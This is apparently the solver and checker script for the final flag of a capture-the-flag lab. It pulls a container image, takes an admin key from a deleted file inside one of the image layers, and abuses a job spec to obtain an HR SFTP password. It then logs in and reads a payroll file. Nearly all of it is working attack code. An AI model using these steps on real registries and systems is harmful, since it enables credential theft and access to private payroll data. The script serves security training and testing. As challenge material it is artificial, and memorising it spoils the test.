#!/bin/bash
# Final, Payday. The chain from the agent bundle to the 2026 payroll file:
# the bundle's registry credential pulls cell/api:1.8 (F11), whose deleted seed
# file has the Admin key; the Admin key and an own agent turn a job spec into
# the hr-sftp password (F2); that password logs in to HR's SFTP server, where
# the last row of private/salaries_2026.csv holds the flag.
# Uses only the bundle credential; the other secrets are found on the way.
. "$(dirname "$0")/../lib.sh"
REG=${REGISTRY:-http://registry:5000}
HOST=${SFTP_HOST:-proxy} PORT=${SFTP_PORT:-2222}
export AGENTCTL_HOME
AGENTCTL_HOME=$(mktemp -d)
POOL="payday-$RANDOM$RANDOM"

# 1. One Registry: the Admin key from the deleted layer file.
KEY=$(python3 - "$REG" "agent-pull:$REGISTRY_PULL_PASSWORD" <<'PY'
import gzip, io, re, sys, tarfile, httpx
reg, cred = sys.argv[1], tuple(sys.argv[2].split(":", 1))
accept = "application/vnd.oci.image.manifest.v1+json, application/vnd.docker.distribution.manifest.v2+json"
with httpx.Client(auth=cred, timeout=20) as c:
    for layer in c.get(f"{reg}/v2/cell/api/manifests/1.8", headers={"Accept": accept}).json()["layers"]:
        with tarfile.open(fileobj=io.BytesIO(gzip.decompress(c.get(f"{reg}/v2/cell/api/blobs/{layer['digest']}").content))) as t:
            for m in t.getmembers():
                if m.name.endswith("app/seed/hoppa.env") and m.isfile():
                    print(re.search(r"^ADMIN_API_KEY=(\S+)", t.extractfile(m).read().decode(), re.M).group(1))
PY
)
check_eq "$KEY" "$ADMIN_API_KEY" "cell/api:1.8 gives the Admin key"

# 2. Tailored Spec: an own pool, agent and job hand over the hr-sftp password.
req POST /api/v1/compute/pools "$KEY" "{\"workspace\": \"hr\", \"name\": \"$POOL\"}"
req POST "/api/v1/compute/pools/$POOL/enrollment-tokens" "$KEY"
agentctl enroll --token "$(jq -r .token <<<"$BODY")" --name payday >/dev/null 2>&1
req POST /api/v1/compute/jobs "$KEY" "{\"pool\": \"$POOL\", \"spec\": {\"inputPath\": \"/tmp/x\", \"secretRefs\": [\"hr-sftp\"]}}"
JOB=$(jq -r .id <<<"$BODY")
agentctl lease "$JOB" >/dev/null 2>&1
PASSWORD=$(agentctl secrets "$JOB" 2>/dev/null | jq -r '.secrets["hr-sftp"]')
check_eq "$PASSWORD" "$HR_SFTP_PASSWORD" "the own agent receives the hr-sftp password"

# 3. Payday: log in to SFTP directly and read the 2026 payroll file.
LAST=$(python3 - "$HOST" "$PORT" "$PASSWORD" <<'PY'
import sys, paramiko
host, port, password = sys.argv[1], int(sys.argv[2]), sys.argv[3]
c = paramiko.SSHClient(); c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
c.connect(host, port, username="hr", password=password, timeout=5, allow_agent=False, look_for_keys=False)
print(c.open_sftp().open("/private/salaries_2026.csv").read().decode().strip().splitlines()[-1])
PY
)
BODY=$LAST
check_contains "Payroll sign-off 2026" "the last row of salaries_2026.csv is the payroll sign-off"
check_contains "$FLAG_FINAL" "and it holds the final flag"
check_absent "$FLAG_03" "which is not challenge 3's 2025 flag"

summary
